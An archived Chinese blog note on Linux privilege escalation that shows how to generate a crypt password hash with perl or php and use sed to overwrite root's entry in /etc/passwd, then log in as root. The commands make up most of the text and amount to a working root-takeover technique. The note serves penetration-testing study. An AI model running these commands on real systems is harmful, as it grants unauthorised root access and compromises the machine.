---
title: 一些提权小记-Linux
author: Potatowo
blog_name: Potatowo
blog_url: https://blog.potatowo.top/
source_url: https://blog.potatowo.top/2025/01/18/%E4%B8%80%E4%BA%9B%E6%8F%90%E6%9D%83%E5%B0%8F%E8%AE%B0
published_at: '2025-01-18'
archived_at: '2027-01-02'
category: 02-redteam-intranet
tags:
- WEB
- 提权
summary: 提权小记
license: 版权归原作者所有
content_hash: sha256:552b7691c21261b797743a12e4df4f721b9632ba4affaa9b9e9b94bd7bd38eb5
---

> **原文标题**：一些提权小记-Linux
> **作者 / 博客**：Potatowo（[Potatowo](https://blog.potatowo.top/)）
> **原文链接**：<https://blog.potatowo.top/2025/01/18/%E4%B8%80%E4%BA%9B%E6%8F%90%E6%9D%83%E5%B0%8F%E8%AE%B0>
> **发布日期**：2025-01-18 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

一些可能方便的文章

- <https://gtfobins.github.io/>

### passwd提权

```ada
perl -le 'print crypt("passwd", "root")'
```

或

```csp
php -r "print(crypt('passwd','root'));"
```

![](./images/01.webp)

生成的密码写入passwd

```nginx
sed -i 's|root:$6$xAWflFdhEPkqhGZM$61bBGioVAE/tC6iqqv9a6kZl7IEeMzdrQPAdntgP2HkHve6VTSQUzAPpBB
i.ksWHwakz7AKhLueVo3/nzHqCQ.|root:roxCyAljK9MuM|g' /etc/passwd
```

> 若待替换的字符串中包含/等敏感字符，可以在s后面更换指定分隔符

此时passwd已经被更改

![](./images/02.webp)

随后就能使用passwd作为密码登录

![](./images/03.webp)
